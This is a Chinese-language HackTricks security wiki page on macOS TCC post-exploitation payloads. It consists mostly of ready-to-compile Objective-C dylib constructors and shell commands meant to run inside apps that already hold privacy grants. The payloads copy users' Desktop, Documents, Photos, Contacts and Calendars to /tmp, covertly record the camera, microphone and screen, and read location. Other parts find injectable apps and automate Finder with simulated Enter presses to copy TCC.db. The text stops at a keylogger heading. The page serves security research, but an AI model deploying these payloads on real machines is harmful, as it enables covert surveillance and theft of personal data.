# <span class="translation-source-anchor" id="macos-tcc-payloads"></span>macOS TCC 载荷

{{#include ../../../../banners/hacktricks-training.md}}

> [!TIP]
> TCC 授权取决于请求资源的**进程身份**。在利用后的阶段，通常的目标是将这些载荷**注入已获批准的应用**（或以其他方式在该应用的包／签名上下文中执行），而不是运行一个会触发自身提示的新辅助程序。
>
> 对于**屏幕录制**、**输入监控**和**合成输入**，现代 macOS 还提供了显式的预检／请求 API，例如 `CGPreflightScreenCaptureAccess`、`CGRequestScreenCaptureAccess`、`CGRequestListenEventAccess` 和 `CGRequestPostEventAccess`。

> [!WARNING]
> 这仍然是一条非常现实的攻击路径：近期针对 Microsoft macOS 应用的权限窃取研究表明，**薄弱的库验证／插件加载机制**可能让攻击者复用受害者应用已获准访问的**摄像头**、**麦克风**以及其他 TCC 权限，而不会再次触发提示。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="quick-triage-before-using-a-payload"></span>使用载荷前的快速分诊

近期的权限窃取研究一再印证了相同的工作流程：先找到一个已拥有所需 TCC 授权的应用，再确认它是否是切实可行的注入目标。<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "select service, client from access where auth_value=2 and service in ('kTCCServiceCamera','kTCCServiceMicrophone','kTCCServiceScreenCapture','kTCCServiceAccessibility') order by service, client;"

codesign -d --entitlements :- /Applications/Target.app 2>/dev/null | \
  egrep 'disable-library-validation|allow-dyld-environment-variables'
```

如果目标还会加载攻击者控制的插件／框架，这些载荷就会有意思得多。若想了解进入已获批准的进程后可采用的更广泛的利用后思路，请查看[这个相关页面](macos-tcc-credential-and-data-theft.md)。

### <span class="translation-source-anchor" id="desktop"></span>桌面

- **Entitlement**：无
- **TCC**：kTCCServiceSystemPolicyDesktopFolder

{{#tabs}}
{{#tab name="ObjetiveC"}}
将 `$HOME/Desktop` 复制到 `/tmp/desktop`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Desktop"];
    NSString *tmpPhotosPath = @"/tmp/desktop";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/Desktop` 复制到 `/tmp/desktop`。

```bash
cp -r "$HOME/Desktop" "/tmp/desktop"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="documents"></span>文稿

- **Entitlement**：无
- **TCC**：`kTCCServiceSystemPolicyDocumentsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
将 `$HOME/Documents` 复制到 `/tmp/documents`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *tmpPhotosPath = @"/tmp/documents";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/`Documents 复制到 `/tmp/documents`。

```bash
cp -r "$HOME/Documents" "/tmp/documents"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="downloads"></span>下载

- **Entitlement**：无
- **TCC**：`kTCCServiceSystemPolicyDownloadsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
将 `$HOME/Downloads` 复制到 `/tmp/downloads`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Downloads"];
    NSString *tmpPhotosPath = @"/tmp/downloads";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/Downloads` 复制到 `/tmp/downloads`。

```bash
cp -r "$HOME/Downloads" "/tmp/downloads"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="photos-library"></span>照片图库

- **授权**：`com.apple.security.personal-information.photos-library`
- **TCC**：`kTCCServicePhotos`

{{#tabs}}
{{#tab name="ObjetiveC"}}
将 `$HOME/Pictures/Photos Library.photoslibrary` 复制到 `/tmp/photos`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Pictures/Photos Library.photoslibrary"];
    NSString *tmpPhotosPath = @"/tmp/photos";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/Pictures/Photos Library.photoslibrary` 复制到 `/tmp/photos`。

```bash
cp -r "$HOME/Pictures/Photos Library.photoslibrary" "/tmp/photos"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="contacts"></span>通讯录

- **授权**：`com.apple.security.personal-information.addressbook`
- **TCC**：`kTCCServiceAddressBook`

{{#tabs}}
{{#tab name="ObjetiveC"}}
将 `$HOME/Library/Application Support/AddressBook` 复制到 `/tmp/contacts`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support/AddressBook"];
    NSString *tmpPhotosPath = @"/tmp/contacts";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/Library/Application Support/AddressBook` 复制到 `/tmp/contacts`。

```bash
cp -r "$HOME/Library/Application Support/AddressBook" "/tmp/contacts"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="calendar"></span>日历

- **授权**：`com.apple.security.personal-information.calendars`
- **TCC**：`kTCCServiceCalendar`

{{#tabs}}
{{#tab name="ObjectiveC"}}
将 `$HOME/Library/Calendars` 复制到 `/tmp/calendars`。

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Calendars/"];
    NSString *tmpPhotosPath = @"/tmp/calendars";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
将 `$HOME/Library/Calendars` 复制到 `/tmp/calendars`。

```bash
cp -r "$HOME/Library/Calendars" "/tmp/calendars"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="camera"></span>相机

- **授权**：`com.apple.security.device.camera`
- **TCC**：`kTCCServiceCamera`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
录制一段 3 秒视频，并将其保存到 **`/tmp/recording.mov`**<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from: https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface VideoRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>
@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *videoDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *movieFileOutput;
- (void)startRecording;
- (void)stopRecording;
@end
@implementation VideoRecorder
- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}
- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;
    AVCaptureDevice *videoDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    NSError *error;
    self.videoDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:videoDevice error:&error];
    if (error) {
        NSLog(@"Error setting up video device input: %@", [error localizedDescription]);
        return;
    }
    if ([self.captureSession canAddInput:self.videoDeviceInput]) {
        [self.captureSession addInput:self.videoDeviceInput];
    }
    self.movieFileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([self.captureSession canAddOutput:self.movieFileOutput]) {
        [self.captureSession addOutput:self.movieFileOutput];
    }
}
- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = @"/tmp/recording.mov";
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.movieFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}
- (void)stopRecording {
    [self.movieFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}
#pragma mark - AVCaptureFileOutputRecordingDelegate
- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
}
@end
__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    VideoRecorder *videoRecorder = [[VideoRecorder alloc] init];
    [videoRecorder startRecording];
    [NSThread sleepForTimeInterval:3.0];
    [videoRecorder stopRecording];
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:3.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
检查程序是否有权访问相机。<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface CameraAccessChecker : NSObject
+ (BOOL)hasCameraAccess;
@end
@implementation CameraAccessChecker
+ (BOOL)hasCameraAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to camera granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to camera denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    [CameraAccessChecker hasCameraAccess];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
如果当前进程状态仍为 `NotDetermined`，则触发相机权限提示。<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void camprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL granted) {
        NSLog(@"Camera prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
使用相机拍照

```bash
ffmpeg -framerate 30 -f avfoundation -i "0" -frames:v 1 /tmp/capture.jpg
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="microphone"></span>麦克风

- **授权**：**com.apple.security.device.audio-input**
- **TCC**：`kTCCServiceMicrophone`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
录制 5 秒音频并保存到 `/tmp/recording.m4a`<sup>[[6]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// Code from https://www.vicarius.io/vsociety/posts/cve-2023-26818-exploit-macos-tcc-bypass-w-telegram-part-1-2
// gcc -dynamiclib -framework Foundation -framework AVFoundation Micexploit.m -o Micexploit.dylib

@interface AudioRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>

@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *audioDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *audioFileOutput;

- (void)startRecording;
- (void)stopRecording;

@end

@implementation AudioRecorder

- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}

- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;

    AVCaptureDevice *audioDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeAudio];
    NSError *error;
    self.audioDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:audioDevice error:&error];

    if (error) {
        NSLog(@"Error setting up audio device input: %@", [error localizedDescription]);
        return;
    }

    if ([self.captureSession canAddInput:self.audioDeviceInput]) {
        [self.captureSession addInput:self.audioDeviceInput];
    }

    self.audioFileOutput = [[AVCaptureMovieFileOutput alloc] init];

    if ([self.captureSession canAddOutput:self.audioFileOutput]) {
        [self.captureSession addOutput:self.audioFileOutput];
    }
}

- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = [NSTemporaryDirectory() stringByAppendingPathComponent:@"recording.m4a"];
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.audioFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}

- (void)stopRecording {
    [self.audioFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}

#pragma mark - AVCaptureFileOutputRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
    NSLog(@"Saved to %@", outputFileURL.path);
}

@end

__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {

    freopen("/tmp/logs.txt", "a", stderr);
    AudioRecorder *audioRecorder = [[AudioRecorder alloc] init];

    [audioRecorder startRecording];
    [NSThread sleepForTimeInterval:5.0];
    [audioRecorder stopRecording];

    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
检查应用是否有权访问麦克风。<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// From https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4
// gcc -framework Foundation -framework AVFoundation -dynamiclib MicTest.m -o MicTest.dylib

@interface MicrophoneAccessChecker : NSObject
+ (BOOL)hasMicrophoneAccess;
@end
@implementation MicrophoneAccessChecker
+ (BOOL)hasMicrophoneAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to microphone granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to microphone denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    [MicrophoneAccessChecker hasMicrophoneAccess];
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
如果当前进程仍为 `NotDetermined`，则触发麦克风权限提示。<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void micprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL granted) {
        NSLog(@"Microphone prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
录制 5 秒音频并保存到 `/tmp/recording.wav`

```bash
# Check the microphones
ffmpeg -f avfoundation -list_devices true -i ""
# Use microphone from index 1 from the previous list to record
ffmpeg -f avfoundation -i ":1" -t 5 /tmp/recording.wav
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="system-audio-core-audio-process-taps"></span>系统音频（Core Audio 进程 Tap）

- **授权**：对于未启用沙盒的客户端，没有专用的系统音频捕获授权（仍适用常规沙盒限制）
- **使用说明**：`NSAudioCaptureUsageDescription`
- **TCC**：系统音频录制（独立于麦克风授权）

在 **macOS 14.2+** 中，Core Audio 进程 Tap 可以复制选定进程、进程组或全局混音输出的音频，而无需安装虚拟回环驱动程序。底层调用链为 `CATapDescription` -> `AudioHardwareCreateProcessTap` -> 私有聚合设备 -> `AudioDeviceIOProc`；首次通过包含该 Tap 的聚合设备启动录制时，macOS 会请求“系统音频录制”权限。程序包必须包含 `NSAudioCaptureUsageDescription`，否则授权流程无法正常运行。<sup>[[7]](#references)</sup>

如需快速获取录制内容，[`catap`](https://github.com/sbetko/catap) 封装了 Tap、聚合设备、IO 回调、WAV 写入器和清理流程：<sup>[[8]](#references)</sup>

```bash
python3 -m venv /tmp/catap-env
source /tmp/catap-env/bin/activate
pip install catap
catap list-apps
catap record Safari -d 10 -o /tmp/safari.wav
catap record --system -d 10 -o /tmp/system-mix.wav
```

> [!WARNING]
> TCC 会将命令行工具的录制归属到**承载它的终端应用**，而不只是 Python 进程。如果没有“系统音频录制”授权，Core Audio 图可能仍会启动并正常传递大小正确、但**填充为零的缓冲区**，很容易误以为录制到了安静的目标音频。授予承载应用权限，重新启动它，然后使用已知可听见的音源再次测试；`catap` 还会报告录音是否只有静音。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="location"></span>位置

> [!TIP]
> 若要让应用获取位置，**定位服务**（在“隐私与安全性”中）**必须启用**；如果未启用，应用将无法访问位置。

- **授权**：`com.apple.security.personal-information.location`
- **TCC**：已记录在 `/var/db/locationd/clients.plist` 中

{{#tabs}}
{{#tab name="ObjectiveC"}}
将位置写入 `/tmp/logs.txt`

```objectivec
#include <syslog.h>
#include <stdio.h>
#import <Foundation/Foundation.h>
#import <CoreLocation/CoreLocation.h>

@interface LocationManagerDelegate : NSObject <CLLocationManagerDelegate>
@end

@implementation LocationManagerDelegate

- (void)locationManager:(CLLocationManager *)manager didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *location = [locations lastObject];
    NSLog(@"Current location: %@", location);
    exit(0); // Exit the program after receiving the first location update
}

- (void)locationManager:(CLLocationManager *)manager didFailWithError:(NSError *)error {
    NSLog(@"Error getting location: %@", error);
    exit(1); // Exit the program on error
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSLog(@"Getting location");
    CLLocationManager *locationManager = [[CLLocationManager alloc] init];
    LocationManagerDelegate *delegate = [[LocationManagerDelegate alloc] init];
    locationManager.delegate = delegate;

    [locationManager requestWhenInUseAuthorization]; // or use requestAlwaysAuthorization
    [locationManager startUpdatingLocation];

    NSRunLoop *runLoop = [NSRunLoop currentRunLoop];
    while (true) {
        [runLoop runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    }

    NSLog(@"Location completed successfully.");
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="Shell"}}
从 shell 获取当前位置。<sup>[[2]](#references)</sup>

```bash
# Fast option: use a dedicated CoreLocation CLI helper
brew install --cask corelocationcli
CoreLocationCLI --json

# Keep printing updates while the device moves
CoreLocationCLI --watch --format '%latitude %longitude %speed %time'
```

> [!TIP]
> 这仍然取决于是否启用了**定位服务**，以及工具/终端是否获得 TCC 授权。`CoreLocationCLI` 在大多数 Mac 上也依赖 Wi-Fi 辅助定位，因此关闭 Wi-Fi 往往会导致 `kCLErrorDomain error 0`。

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="screen-recording"></span>屏幕录制

- **授权**：无
- **TCC**：`kTCCServiceScreenCapture`

{{#tabs}}
{{#tab name="ObjectiveC"}}
将主屏幕录制 5 秒，保存到 `/tmp/screen.mov`

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// clang -framework Foundation -framework AVFoundation -framework CoreVideo -framework CoreMedia -framework CoreGraphics -o ScreenCapture ScreenCapture.m

@interface MyRecordingDelegate : NSObject <AVCaptureFileOutputRecordingDelegate>
@end

@implementation MyRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)output
    didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
    fromConnections:(NSArray *)connections
    error:(NSError *)error {
    if (error) {
        NSLog(@"Recording error: %@", error);
    } else {
        NSLog(@"Recording finished successfully.");
    }
    exit(0);
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
    AVCaptureSession *captureSession = [[AVCaptureSession alloc] init];
    AVCaptureScreenInput *screenInput = [[AVCaptureScreenInput alloc] initWithDisplayID:CGMainDisplayID()];
    if ([captureSession canAddInput:screenInput]) {
        [captureSession addInput:screenInput];
    }

    AVCaptureMovieFileOutput *fileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([captureSession canAddOutput:fileOutput]) {
        [captureSession addOutput:fileOutput];
    }

    [captureSession startRunning];

    MyRecordingDelegate *delegate = [[MyRecordingDelegate alloc] init];
    [fileOutput startRecordingToOutputFileURL:[NSURL fileURLWithPath:@"/tmp/screen.mov"] recordingDelegate:delegate];

    // Run the loop for 5 seconds to capture
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [fileOutput stopRecording];
    });

    CFRunLoopRun();
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check / Prompt"}}
检查当前进程能否录制屏幕，并在需要时触发 TCC 提示。

```objectivec
#import <Foundation/Foundation.h>
#import <CoreGraphics/CoreGraphics.h>

// clang -framework Foundation -framework CoreGraphics -dynamiclib ScreenCheck.m -o ScreenCheck.dylib

__attribute__((constructor))
static void screencheck(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    BOOL allowed = CGPreflightScreenCaptureAccess();
    if (!allowed) {
        allowed = CGRequestScreenCaptureAccess();
    }
    NSLog(@"Screen capture access: %@", allowed ? @"granted" : @"denied");
    fclose(stderr);
}
```

{{#endtab}}

{{#tab name="Shell"}}
将主屏幕录制 5 秒

```bash
screencapture -V 5 /tmp/screen.mov
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> 在 **macOS 12.3+** 上，`ScreenCaptureKit` 通常是比 `AVCaptureScreenInput` 更好的后渗透原语：它支持高性能流式传输、使用 `SCScreenshotManager` 抓取单帧，以及传输**系统音频**》。近期的 `ScreenCaptureKit` 更新还在 `SCStreamConfiguration` 上添加了 `captureMicrophone` / `microphoneCaptureDeviceID`，并新增了可直接录制到文件的 `SCRecordingOutput`， 因此，一个被劫持的屏幕捕获客户端就能直接保存屏幕和系统音频；如果该进程还持有 `kTCCServiceMicrophone`，也能添加麦克风音频。<sup>[[4]](#references)</sup>若要了解更多滥用桌面会话的原语， 请参阅[这个相关页面](../macos-input-monitoring-screen-capture-accessibility.md)。

### <span class="translation-source-anchor" id="accessibility"></span>辅助功能

- **Entitlement**：无
- **TCC**：`kTCCServiceAccessibility`

利用 TCC 权限控制 Finder 并按下回车键，以此绕过 TCC

{{#tabs}}
{{#tab name="Accept TCC"}}

```objectivec
#import <Foundation/Foundation.h>
#import <ApplicationServices/ApplicationServices.h>
#import <OSAKit/OSAKit.h>

// clang -framework Foundation -framework ApplicationServices -framework OSAKit -o ParallelScript ParallelScript.m
// TODO: Improve to monitor the foreground app and press enter when TCC appears

void SimulateKeyPress(CGKeyCode keyCode) {
    CGEventRef keyDownEvent = CGEventCreateKeyboardEvent(NULL, keyCode, true);
    CGEventRef keyUpEvent = CGEventCreateKeyboardEvent(NULL, keyCode, false);
    CGEventPost(kCGHIDEventTap, keyDownEvent);
    CGEventPost(kCGHIDEventTap, keyUpEvent);
    if (keyDownEvent) CFRelease(keyDownEvent);
    if (keyUpEvent) CFRelease(keyUpEvent);
}

void RunAppleScript() {
    NSLog(@"Starting AppleScript");
    NSString *scriptSource = @"tell application \"Finder\"\n"
                             "set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias\n"
                             "set targetFolder to POSIX file \"/tmp\" as alias\n"
                             "duplicate file sourceFile to targetFolder with replacing\n"
                             "end tell\n";

    NSDictionary *errorDict = nil;
    NSAppleScript *appleScript = [[NSAppleScript alloc] initWithSource:scriptSource];
    [appleScript executeAndReturnError:&errorDict];

    if (errorDict) {
        NSLog(@"AppleScript Error: %@", errorDict);
    }
}

int main() {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
            RunAppleScript();
        });

        // Simulate pressing the Enter key every 0.1 seconds
        NSLog(@"Starting key presses");
        for (int i = 0; i < 10; ++i) {
            SimulateKeyPress((CGKeyCode)36); // Key code for Enter
            usleep(100000); // 0.1 seconds
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="Check / Prompt"}}
检查当前进程是否已获得辅助功能信任；如果没有，请求 macOS 显示同意界面。

```objectivec
#import <Foundation/Foundation.h>
#import <ApplicationServices/ApplicationServices.h>
__attribute__((constructor))
static void axprompt(int argc, const char **argv) {
    NSDictionary *opts = @{(__bridge id)kAXTrustedCheckOptionPrompt: @YES};
    BOOL trusted = AXIsProcessTrustedWithOptions((__bridge CFDictionaryRef)opts);
    NSLog(@"Accessibility access: %@", trusted ? @"granted" : @"pending/denied");
}
```

{{#endtab}}

{{#tab name="Keylogger"}}
将按下的按键存储在 **`/tmp/keystrokes.txt`**

